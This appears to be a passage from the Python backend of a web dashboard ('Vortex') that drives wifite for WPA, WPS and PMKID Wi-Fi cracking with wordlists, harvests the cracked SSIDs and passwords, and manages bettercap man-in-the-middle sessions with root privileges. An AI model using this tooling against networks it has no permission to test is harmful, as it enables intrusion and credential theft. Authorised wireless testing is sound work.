            "exit_code": proc.returncode,
            "reports": list_reports(),
        })

    threading.Thread(target=monitor_plugin, daemon=True).start()


@socketio.on("generate_report")
def handle_generate_report():
    handle_run_plugin({"plugin_id": "report_generator"})


# --- Controls ---
@socketio.on("send_input")
def send_input(data):
    """Send text input to the active subprocess (e.g., wifite target selection)."""
    text = data.get("text", "")
    if state["process"] and state["process"].poll() is None:
        try:
            state["process"].stdin.write(text + "\n")
            state["process"].stdin.flush()
            socketio.emit("terminal_output", {
                "stage": "input",
                "line": f"> {text}",
                "clean": f"> {text}",
            })
        except Exception as e:
            socketio.emit("terminal_output", {
                "stage": "input",
                "line": f"[-] Input error: {e}",
                "clean": f"[-] Input error: {e}",
            })


@socketio.on("stop_process")
def stop_process():
    """Kill the active subprocess (graceful SIGINT first for ARP restore) and restore interface."""
    if state["process"] and state["process"].poll() is None:
        try:
            state["process"].send_signal(signal.SIGINT)
            state["process"].wait(timeout=2)
        except Exception:
            try:
                state["process"].terminate()
                state["process"].wait(timeout=1)
            except Exception:
                state["process"].kill()

    # Always restore the interface when stopping (handles both <iface>mon and in-place <iface>)
    iface = state.get("selected_iface", "")
    sudo_pfx = _sudo_prefix()
    if iface:
        subprocess.run(
            f"{sudo_pfx}bash -c '"
            f"if iw dev 2>/dev/null | grep -qE \"{iface}mon|type monitor\"; then "
            f"airmon-ng stop {iface}mon 2>/dev/null || true; "
            f"airmon-ng stop {iface} 2>/dev/null || true; "
            f"ip link set {iface} down 2>/dev/null || true; "
            f"iw dev {iface} set type managed 2>/dev/null || true; "
            f"ip link set {iface} up 2>/dev/null || true; "
            f"systemctl restart NetworkManager 2>/dev/null || true; fi'",
            shell=True, capture_output=True
        )
        socketio.emit("terminal_output", {
            "stage": "system",
            "line": f"[+] Process halted and interface {iface} verified",
            "clean": f"[+] Process halted and interface {iface} verified",
        })

    state["running"] = False
    state["stage"] = 0
    socketio.emit("state_update", {k: v for k, v in state.items() if k != "process"})


@socketio.on("full_reset")
def full_reset():
    """Hard reset — kill everything, restore interface, clear state."""
    stop_process()
    state.update({
        "stage": 0,
        "networks": [],
        "target_ssid": None,
        "target_pass": None,
        "connected_ip": None,
        "bettercap_strategy": None,
        "running": False,
    })
    socketio.emit("state_update", {k: v for k, v in state.items() if k != "process"})


# ---------------------------------------------------------------------------
# Real Interactive PTY Engine for Wifite (identical to `sudo wifite`)
# ---------------------------------------------------------------------------
wifite_pty_state = {
    "master_fd": None,
    "proc": None,
    "running": False,
    "cmd": "",
    "lock": threading.Lock(),
}


def _set_pty_winsize(fd, rows: int, cols: int):
    try:
        r = max(10, min(200, int(rows or 32)))
        c = max(40, min(320, int(cols or 110)))
        fcntl.ioctl(fd, termios.TIOCSWINSZ, struct.pack("HHHH", r, c, 0, 0))
    except Exception:
        pass


def _scan_and_emit_cracked():
    """Read workspace/cracked.txt or cracked.json and notify UI so Stage 3 auto-fills."""
    cracked_file = WORKSPACE_DIR / "cracked.txt"
    if cracked_file.exists():
        try:
            lines = [ln.strip() for ln in cracked_file.read_text(errors="ignore").splitlines() if ln.strip()]
            if len(lines) > 1:
                last = lines[-1].split(",")
                if len(last) >= 5 and last[4].strip():
                    state["target_ssid"] = last[2].strip()
                    state["target_pass"] = last[4].strip()
                    socketio.emit("credentials_found", {
                        "ssid": state["target_ssid"],
                        "password": state["target_pass"],
                    })
                    return
        except Exception:
            pass
    cracked_json = WORKSPACE_DIR / "cracked.json"
    if cracked_json.exists():
        try:
            entries = json.loads(cracked_json.read_text(errors="ignore"))
            if isinstance(entries, list) and entries:
                last_e = entries[-1]
                ssid_v = (last_e.get("essid") or "").strip()
                psk_v = (last_e.get("psk") or last_e.get("key") or "").strip()
                if ssid_v and psk_v:
                    state["target_ssid"] = ssid_v
                    state["target_pass"] = psk_v
                    socketio.emit("credentials_found", {"ssid": ssid_v, "password": psk_v})
        except Exception:
            pass


def _restore_wifi_interfaces(iface: str = ""):
    """Stop monitor mode via airmon-ng stop on <iface> and *mon* interfaces, then restart NetworkManager."""
    sudo_pfx = _sudo_prefix()
    target_if = (iface or state.get("selected_iface") or "").strip()
    target_q = shlex.quote(target_if) if target_if else ""
    script_cmd = (
        f"{sudo_pfx}bash -c '"
        "for m in $(iw dev 2>/dev/null | awk \"$1==\\\"Interface\\\" && $2~/mon/{print $2}\"); do "
        "  airmon-ng stop \"$m\" >/dev/null 2>&1 || true; "
        "done; "
        "for w in $(iw dev 2>/dev/null | awk \"$1==\\\"Interface\\\"{i=$2} $1==\\\"type\\\" && $2==\\\"monitor\\\"{print i}\"); do "
        "  airmon-ng stop \"$w\" >/dev/null 2>&1 || true; "
        "  ip link set \"$w\" down 2>/dev/null || true; "
        "  iw dev \"$w\" set type managed 2>/dev/null || true; "
        "  ip link set \"$w\" up 2>/dev/null || true; "
        "done; "
        + (
            f"airmon-ng stop {target_q}mon >/dev/null 2>&1 || true; "
            f"airmon-ng stop {target_q} >/dev/null 2>&1 || true; "
            f"ip link set {target_q} down 2>/dev/null || true; "
            f"iw dev {target_q} set type managed 2>/dev/null || true; "
            f"ip link set {target_q} up 2>/dev/null || true; "
            if target_if else
            "for w in $(iw dev 2>/dev/null | awk \"$1==\\\"Interface\\\"{print $2}\"); do "
            "  airmon-ng stop \"$w\" >/dev/null 2>&1 || true; "
            "  ip link set \"$w\" down 2>/dev/null || true; "
            "  iw dev \"$w\" set type managed 2>/dev/null || true; "
            "  ip link set \"$w\" up 2>/dev/null || true; "
            "done; "
        )
        + "systemctl restart NetworkManager >/dev/null 2>&1 || true'"
    )
    try:
        subprocess.run(script_cmd, shell=True, capture_output=True, timeout=15)
    except Exception:
        pass


def _stop_wifite_pty(restore_wifi: bool = False, iface: str = ""):
    with wifite_pty_state["lock"]:
        proc = wifite_pty_state["proc"]
        mfd = wifite_pty_state["master_fd"]
        wifite_pty_state["proc"] = None
        wifite_pty_state["master_fd"] = None
        wifite_pty_state["running"] = False

    if proc and proc.poll() is None:
        try:
            pgid = os.getpgid(proc.pid)
            os.killpg(pgid, signal.SIGINT)
            proc.wait(timeout=2)
        except Exception:
            try:
                pgid = os.getpgid(proc.pid)
                os.killpg(pgid, signal.SIGTERM)
                proc.wait(timeout=1.5)
            except Exception:
                try:
                    os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
                except Exception:
                    pass
    if mfd is not None:
        try:
            os.close(mfd)
        except OSError:
            pass
    if restore_wifi:
        _restore_wifi_interfaces(iface)


@socketio.on("wifite_pty_status")
def handle_wifite_pty_status():
    emit("wifite_pty_status", {
        "running": bool(wifite_pty_state["running"]),
        "cmd": wifite_pty_state["cmd"],
    })


@socketio.on("wifite_pty_start")
def handle_wifite_pty_start(data=None):
    """Spawn native interactive `wifite` inside a real Linux PTY (zero buffering, full ANSI)."""
    data = data or {}
    if not shutil.which("wifite"):
        emit("wifite_pty_output", {"data": "\r\n\x1b[31m[-] wifite binary not found in PATH (/usr/sbin).\x1b[0m\r\n"})
        emit("wifite_pty_exit", {"code": 127})
        return

    if not _has_root_privileges():
        emit("wifite_pty_output", {
            "data": "\r\n\x1b[31m[-] Root privileges required to run Wifite.\r\n"
                    "    Restart Vortex with: sudo ./vortex_web.sh restart\x1b[0m\r\n"
        })
        emit("wifite_pty_exit", {"code": 1})
        return

    # Stop any previous PTY session cleanly
    _stop_wifite_pty(restore_wifi=False)

    os.makedirs(str(WORKSPACE_DIR), exist_ok=True)
    os.makedirs(str(HS_DIR), exist_ok=True)
    os.makedirs(str(LOGS_DIR), exist_ok=True)

    cmd = []
    if os.geteuid() != 0:
        cmd.extend(["sudo", "-n"])
    cmd.append("wifite")

    mode = str(data.get("mode", "default")).strip().lower()
    iface = str(data.get("iface") or "").strip()
    if mode == "iface" and iface:
        cmd.extend(["-i", iface])
    elif mode == "pmkid":
        cmd.append("--pmkid")
        if iface:
            cmd.extend(["-i", iface])
    elif mode == "wps":
        cmd.append("--wps-only")
        if iface:
            cmd.extend(["-i", iface])
    elif mode == "wpa":
        cmd.append("--wpa")
        if iface:
            cmd.extend(["-i", iface])

    if data.get("use_hs_dir", True):
        cmd.extend(["--hs-dir", str(HS_DIR)])
    if data.get("kill_conflicts", False):
        cmd.append("--kill")
    if data.get("use_dict", False):
        dict_path = str(data.get("dict_path") or "").strip()
        if not dict_path:
            for cand in ("/usr/share/wordlists/rockyou.txt", "/tmp/rockyou.txt", "/usr/share/wordlists/fasttrack.txt"):
                if os.path.exists(cand):
                    dict_path = cand
                    break
        if dict_path and os.path.exists(dict_path):
            cmd.extend(["--dict", dict_path])

    extra_args = str(data.get("extra_args") or "").strip()
    if extra_args:
        try:
            cmd.extend(shlex.split(extra_args))
        except ValueError as exc:
            emit("wifite_pty_output", {"data": f"\r\n\x1b[31m[-] Invalid extra arguments: {exc}\x1b[0m\r\n"})
            emit("wifite_pty_exit", {"code": 2})
            return

    rows = int(data.get("rows") or 32)
    cols = int(data.get("cols") or 110)

    master_fd, slave_fd = pty.openpty()
    _set_pty_winsize(master_fd, rows, cols)
    _set_pty_winsize(slave_fd, rows, cols)

    env = os.environ.copy()
    env["TERM"] = "xterm-256color"
    env["COLORTERM"] = "truecolor"
    env["PYTHONUNBUFFERED"] = "1"
    env["LC_ALL"] = env.get("LC_ALL", "C.UTF-8")
    env["PATH"] = f"/usr/local/sbin:/usr/sbin:/sbin:{env.get('PATH', '')}"

    def _preexec():
        os.setsid()
        fcntl.ioctl(slave_fd, termios.TIOCSCTTY, 0)

    try:
        proc = subprocess.Popen(
            cmd,
            stdin=slave_fd,
            stdout=slave_fd,
            stderr=slave_fd,
            cwd=str(WORKSPACE_DIR),
            env=env,
            preexec_fn=_preexec,
            close_fds=True,
        )
    except Exception as exc:
        os.close(master_fd)
        os.close(slave_fd)
        emit("wifite_pty_output", {"data": f"\r\n\x1b[31m[-] Failed to launch wifite: {exc}\x1b[0m\r\n"})
        emit("wifite_pty_exit", {"code": 1})
        return
    finally:
        try:
            os.close(slave_fd)
        except OSError:
            pass

    cmd_display = " ".join(shlex.quote(c) for c in cmd)
    with wifite_pty_state["lock"]:
        wifite_pty_state["master_fd"] = master_fd
        wifite_pty_state["proc"] = proc
        wifite_pty_state["running"] = True
        wifite_pty_state["cmd"] = cmd_display

    socketio.emit("wifite_pty_status", {"running": True, "cmd": cmd_display})
    socketio.emit("wifite_pty_output", {
        "data": f"\x1b[90m$ {cmd_display}\x1b[0m\r\n"
    })

    def _pump_pty():
        exit_code = 0
        try:
            while True:
                with wifite_pty_state["lock"]:
                    cur_fd = wifite_pty_state["master_fd"]
                if cur_fd is None or cur_fd != master_fd:
                    break
                try:
                    rlist, _, _ = select.select([master_fd], [], [], 0.2)
                except (OSError, ValueError):
                    break
                if rlist:
                    try:
                        chunk = os.read(master_fd, 4096)
                    except OSError as exc:
                        if exc.errno == errno.EIO:
                            break
                        break
                    if not chunk:
                        break
                    socketio.emit("wifite_pty_output", {
                        "data": chunk.decode("utf-8", errors="replace")
                    })
                elif proc.poll() is not None:
                    # Drain any remaining bytes after process exits
                    try:
                        while True:
                            rr, _, _ = select.select([master_fd], [], [], 0.05)
                            if not rr:
                                break
                            tail = os.read(master_fd, 4096)
                            if not tail:
                                break
                            socketio.emit("wifite_pty_output", {
                                "data": tail.decode("utf-8", errors="replace")
                            })
                    except OSError:
                        pass
                    break
        finally:
            try:
                exit_code = proc.wait(timeout=1)
            except Exception:
                exit_code = proc.returncode if proc.returncode is not None else -1
            with wifite_pty_state["lock"]:
                if wifite_pty_state["master_fd"] == master_fd:
                    wifite_pty_state["master_fd"] = None
                    wifite_pty_state["proc"] = None
                    wifite_pty_state["running"] = False
            try:
                os.close(master_fd)
            except OSError:
                pass
            _scan_and_emit_cracked()
            # Automatically run airmon-ng stop & restart Wi-Fi card whenever Wifite exits
            _restore_wifi_interfaces(iface)
            socketio.emit("wifite_pty_output", {
                "data": f"\r\n\x1b[32m[+] Wi-Fi card restored (airmon-ng stop {iface or 'wlan*'} + NetworkManager restart).\x1b[0m\r\n"
            })
            socketio.emit("wifite_pty_status", {"running": False, "cmd": cmd_display})
            socketio.emit("wifite_pty_exit", {"code": exit_code})

    threading.Thread(target=_pump_pty, daemon=True).start()


@socketio.on("wifite_pty_input")
def handle_wifite_pty_input(data):
    """Forward raw terminal keystrokes (including Ctrl+C / arrow keys) into Wifite PTY."""
    payload = (data or {}).get("data", "")
    if not payload:
        return
    with wifite_pty_state["lock"]:
        mfd = wifite_pty_state["master_fd"]
    if mfd is None:
        return
    try:
        os.write(mfd, payload.encode("utf-8", errors="ignore"))
    except OSError:
        pass


@socketio.on("wifite_pty_resize")
def handle_wifite_pty_resize(data):
    """Sync xterm.js viewport rows/cols to the real PTY."""
    with wifite_pty_state["lock"]:
        mfd = wifite_pty_state["master_fd"]
    if mfd is None:
        return
    _set_pty_winsize(mfd, (data or {}).get("rows", 32), (data or {}).get("cols", 110))


@socketio.on("wifite_pty_signal")
def handle_wifite_pty_signal(data):
    """Send Ctrl+C (advances wifite scan->target select), EOF, or hard-kill."""
    sig = str((data or {}).get("sig", "INT")).upper()
    with wifite_pty_state["lock"]:
        mfd = wifite_pty_state["master_fd"]
        proc = wifite_pty_state["proc"]
    if sig == "KILL":
        _stop_wifite_pty(restore_wifi=bool((data or {}).get("restore", True)))
        socketio.emit("wifite_pty_output", {"data": "\r\n\x1b[33m[!] Wifite process terminated & Wi-Fi card restored (airmon-ng stop).\x1b[0m\r\n"})
        socketio.emit("wifite_pty_status", {"running": False, "cmd": ""})
        return
    if sig == "INT" and mfd is not None:
        try:
            os.write(mfd, b"\x03")
        except OSError:
            if proc and proc.poll() is None:
                try:
                    os.killpg(os.getpgid(proc.pid), signal.SIGINT)
                except Exception:
                    pass
    elif sig == "EOF" and mfd is not None:
        try:
            os.write(mfd, b"\x04")
        except OSError:
            pass


@socketio.on("wifite_pty_stop")
def handle_wifite_pty_stop(data=None):
    restore = bool((data or {}).get("restore", True))
    _stop_wifite_pty(restore_wifi=restore)
    emit("wifite_pty_status", {"running": False, "cmd": ""})


@socketio.on("wifite_restore_wifi")
def handle_wifite_restore_wifi(data=None):
    iface = str((data or {}).get("iface") or state.get("selected_iface") or "").strip()
    _restore_wifi_interfaces(iface)
    emit("wifite_pty_output", {
        "data": f"\r\n\x1b[32m[+] Monitor interfaces stopped & NetworkManager restarted ({iface or 'all'}).\x1b[0m\r\n"
    })
    emit("wifite_wifi_restored", {"iface": iface})


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
if __name__ == "__main__":
    if (
        os.geteuid() != 0
        and "--no-elevate" not in sys.argv
        and os.environ.get("VORTEX_NO_ELEVATE") != "1"
        and sys.stdin.isatty()
        and shutil.which("sudo")
    ):
        print("[*] Vortex Web Dashboard requires root privileges for RF capture & MITM.")
        print("[*] Requesting one-time sudo access...")
        try:
            os.execvp("sudo", ["sudo", "-E", f"PATH={os.environ['PATH']}", sys.executable, *sys.argv])
        except Exception:
            pass

    os.makedirs(str(WORKSPACE_DIR), exist_ok=True)
    os.makedirs(str(LOGS_DIR), exist_ok=True)
    os.makedirs(str(HS_DIR), exist_ok=True)
    os.makedirs(str(CAPTURES_DIR), exist_ok=True)
    os.makedirs(str(REPORTS_DIR), exist_ok=True)

    # Register independent bettercap module events
    register_bettercap_events(socketio)

    print(f"\n🌪️  Vortex Web Dashboard")
    print(f"   http://localhost:1337")
    print(f"   http://localhost:1337/bettercap  ← Bettercap Operations Center")
    print(f"   http://localhost:1337/v2         ← Vortex UI v2 (Minimal Futuristic Console)\n")
    print(f"   Base dir  : {BASE_DIR}")
    print(f"   Workspace : {WORKSPACE_DIR}\n")

    def _cleanup_on_exit(*_args):
        _stop_wifite_pty(restore_wifi=False)
        proc = state.get("process")
        if proc and proc.poll() is None:
            try:
                proc.send_signal(signal.SIGINT)
                proc.wait(timeout=2)
            except Exception:
                try:
                    proc.terminate()
                except Exception:
                    pass
        sys.exit(0)

    signal.signal(signal.SIGTERM, _cleanup_on_exit)
    signal.signal(signal.SIGINT, _cleanup_on_exit)

    socketio.run(app, host="0.0.0.0", port=1337, debug=False, allow_unsafe_werkzeug=True)
